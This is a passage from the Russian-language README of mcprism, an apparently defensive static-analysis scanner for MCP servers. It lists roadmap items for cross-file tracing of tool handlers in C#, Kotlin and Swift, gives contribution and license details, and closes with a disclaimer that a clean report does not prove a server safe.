- [x] Межфайловое отслеживание однозначно разрешённых helper-функций C# при вызовах конкретных типов
- [x] Колбэки `server.addTool` SDK Kotlin и ограниченные цепочки helper-функций в файле и через импорты
- [x] Начальная проверка SAST обработчиков инструментов Swift SDK с `withMethodHandler(CallTool.self)`
- [x] Межфайловое отслеживание уникальных функций верхнего уровня в target Swift Package Manager
- [ ] Расширить анализ потоков данных для динамических вызовов, возвращаемых значений и сложных графов объектов; текущая межфайловая трассировка helper-функций ограничена и зависит от языка. [Подробнее](../SAST.md)
- [ ] Встроенная песочница для live-проверок

## Участие

Issue и PR приветствуются. Хорошее правило — проверка с чётким сигналом, детерминированная и с низким уровнем ложных срабатываний: добавьте её в `internal/rules`, сопоставьте с риском OWASP MCP и приложите тест. Структура кода — в [docs/ARCHITECTURE.md](../ARCHITECTURE.md). Перед открытием PR выполните `go vet ./... && go test ./...`.

Вопросы и опыт использования можно обсуждать в [GitHub Discussions](https://github.com/HUA503/mcprism/discussions).

## Лицензия

[MIT](../../LICENSE) © mcprism contributors.

mcprism — инструмент защиты. Он сообщает о рисках; он не доказывает, что сервер безопасен, и чистый отчёт — не повод доверять серверу, который вы не понимаете.

